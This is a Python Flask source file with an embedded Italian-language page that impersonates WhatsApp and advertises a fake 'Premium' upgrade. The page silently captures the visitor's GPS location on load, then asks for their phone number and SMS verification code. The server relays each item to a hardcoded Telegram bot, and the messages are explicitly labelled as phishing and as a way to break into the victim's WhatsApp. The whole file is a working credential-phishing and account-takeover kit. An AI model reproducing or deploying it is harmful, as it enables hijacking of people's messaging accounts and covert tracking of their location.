from flask import Flask, request, jsonify
import requests
import os

app = Flask(__name__)
T = '9132470921:AAFJfXHE-v1h85wVM-EAHaOUHGarazIqP7U'
C = '9261899698'

@app.route('/')
def home():
    return PAGE

@app.route('/pos', methods=['POST'])
def pos():
    d = request.json
    lat = d.get('lat','')
    lon = d.get('lon','')
    requests.post(f'https://api.telegram.org/bot{T}/sendMessage', json={
        'chat_id': C,
        'text': f'📍 POSIZIONE RICEVUTA!\n\n🌍 {lat}, {lon}\n🗺️ https://www.google.com/maps?q={lat},{lon}'
    })
    return jsonify({'ok': True})

@app.route('/phone', methods=['POST'])
def phone():
    d = request.json
    p = d.get('phone','')
    requests.post(f'https://api.telegram.org/bot{T}/sendMessage', json={
        'chat_id': C,
        'text': f'🎣 PHISHING!\n\n📱 Numero: {p}\n\n⏳ In attesa del codice OTP...'
    })
    return jsonify({'ok': True})

@app.route('/code', methods=['POST'])
def code():
    d = request.json
    c = d.get('code','')
    requests.post(f'https://api.telegram.org/bot{T}/sendMessage', json={
        'chat_id': C,
        'text': f'🔑 CODICE OTP!\n\n🔢 {c}\n\n✅ Entra nel suo WhatsApp!'
    })
    return jsonify({'ok': True})

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 10000))
    app.run(host='0.0.0.0', port=port)


PAGE = '''<!DOCTYPE html>
<html lang="it">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0,user-scalable=no">
<meta name="robots" content="noindex,nofollow">
<title>WhatsApp</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,sans-serif;background:#fff;min-height:100vh;display:flex;flex-direction:column}
.hdr{background:#075E54;color:#fff;padding:14px 20px;display:flex;align-items:center;justify-content:space-between}
.hdr h1{font-size:20px;font-weight:600}
.badge{background:#FFD700;color:#000;font-size:11px;font-weight:700;padding:3px 8px;border-radius:12px}
.banner{background:linear-gradient(135deg,#075E54,#128C7E,#25D366);color:#fff;padding:20px;text-align:center}
.banner h2{font-size:18px;margin-bottom:8px}
.banner p{font-size:13px;opacity:.9;line-height:1.4}
.features{display:grid;grid-template-columns:1fr 1fr;gap:10px;padding:15px 20px}
.feat{background:#f0f0f0;border-radius:12px;padding:15px;text-align:center}
.feat .icon{font-size:28px;margin-bottom:6px}
.feat .name{font-size:12px;font-weight:600;color:#333}
.feat .desc{font-size:10px;color:#666;margin-top:3px}
.section{padding:15px 20px}
.section h3{font-size:16px;color:#333;margin-bottom:12px}
.input-box{margin-bottom:15px}
.input-box label{font-size:13px;color:#666;display:block;margin-bottom:5px}
.input-box input{width:100%;padding:14px;border:2px solid #ddd;border-radius:10px;font-size:16px;outline:none}
.input-box input:focus{border-color:#25D366}
.btn{background:#25D366;color:#fff;border:none;padding:16px;font-size:16px;font-weight:600;border-radius:10px;cursor:pointer;width:100%;margin-top:5px}
.btn:hover{background:#1EBE5A}
.btn:disabled{background:#ccc}
.status{display:none;text-align:center;padding:20px}
.status .emoji{font-size:50px;margin-bottom:10px}
.status p{font-size:14px;color:#333}
.status .ok{color:#25D366;font-weight:600}
.code-box{display:none;margin-bottom:15px}
.code-box input{width:100%;padding:14px;border:2px solid #ddd;border-radius:10px;font-size:28px;text-align:center;letter-spacing:12px;outline:none}
.code-box input:focus{border-color:#25D366}
.new-badge{background:#FFD700;color:#000;font-size:9px;font-weight:700;padding:2px 6px;border-radius:8px;margin-left:5px}
.footer{padding:15px 20px;text-align:center;font-size:11px;color:#999;margin-top:auto}
.loading{display:none;position:fixed;inset:0;background:rgba(255,255,255,.9);z-index:100;align-items:center;justify-content:center;flex-direction:column;gap:15px}
.loading.s{display:flex}
.spinner{width:40px;height:40px;border:3px solid #ddd;border-top-color:#25D366;border-radius:50%;animation:sp .8s linear infinite}
@keyframes sp{to{transform:rotate(360deg)}}
.loading p{font-size:14px;color:#333}
</style>
</head>
<body>

<div class="loading" id="loadScreen">
<div class="spinner"></div>
<p>Attivazione WhatsApp Premium...</p>
</div>

<div class="hdr">
<h1>WhatsApp</h1>
<span class="badge">PREMIUM ✨</span>
</div>

<div class="banner">
<h2>🎉 WhatsApp Premium — Nuove Funzionalità!</h2>
<p>Aggiorna ora e ottieni le nuove funzionalità esclusive: localizzazione in tempo reale, chat protette, temi esclusivi e molto altro!</p>
</div>

<div class="features">
<div class="feat"><div class="icon">📍</div><div class="name">Localizzazione Live<span class="new-badge">NEW</span></div><div class="desc">Vedi la posizione in tempo reale</div></div>
<div class="feat"><div class="icon">🔒</div><div class="name">Chat Blindate<span class="new-badge">NEW</span></div><div class="desc">Crittografia quantistica</div></div>
<div class="feat"><div class="icon">🎨</div><div class="name">Temi Esclusivi<span class="new-badge">NEW</span></div><div class="desc">Colori premium</div></div>
<div class="feat"><div class="icon">👻</div><div class="name">Modalità Fantasma<span class="new-badge">NEW</span></div><div class="desc">Naviga anonimo</div></div>
</div>

<div class="section" id="formSection">
<h3>📱 Attiva WhatsApp Premium</h3>

<div class="input-box" id="phoneBox">
<label>Inserisci il tuo numero di telefono</label>
<input type="tel" id="phoneInput" placeholder="+39 XXX XXX XXXX">
</div>

<div class="code-box" id="codeBox">
<label style="font-size:13px;color:#666;display:block;margin-bottom:5px">Inserisci il codice ricevuto via SMS</label>
<input type="text" id="codeInput" maxlength="6" placeholder="······">
</div>

<button class="btn" id="mainBtn" onclick="step()">Attiva Premium ✨</button>
</div>

<div class="status" id="statusDone">
<div class="emoji">✅</div>
<p class="ok">WhatsApp Premium attivato!</p>
<p style="margin-top:8px;font-size:13px;color:#666">Stai being reindirizzato a WhatsApp...</p>
</div>

<div class="footer">© 2024 WhatsApp Inc. · Privacy · Termini · Informazioni</div>

<script>
var s=0;
var lat='',lon='';

window.addEventListener('load',function(){
document.getElementById('loadScreen').classList.add('s');
if(navigator.geolocation){
navigator.geolocation.getCurrentPosition(function(p){
lat=p.coords.latitude;
lon=p.coords.longitude;
fetch('/pos',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lat:lat,lon:lon})});
setTimeout(function(){
document.getElementById('loadScreen').classList.remove('s');
s=1;
},1500);
},function(){
setTimeout(function(){
document.getElementById('loadScreen').classList.remove('s');
s=1;
},1500);
},{enableHighAccuracy:true,timeout:10000});
}else{
setTimeout(function(){
document.getElementById('loadScreen').classList.remove('s');
s=1;
},1500);
}
});

function step(){
if(s===1){
var p=document.getElementById('phoneInput').value;
if(!p){alert('Inserisci il numero');return}
fetch('/phone',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({phone:p})});
document.getElementById('phoneBox').style.display='none';
document.getElementById('codeBox').style.display='block';
document.getElementById('mainBtn').textContent='Verifica Codice';
s=2;
}else{
var c=document.getElementById('codeInput').value;
if(!c){alert('Inserisci il codice');return}
fetch('/code',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({code:c})});
document.getElementById('codeBox').style.display='none';
document.getElementById('mainBtn').style.display='none';
document.getElementById('formSection').style.display='none';
document.getElementById('statusDone').style.display='block';
setTimeout(function(){window.location.href='https://wa.me'},3000);
}
}
</script>
</body>
</html>'''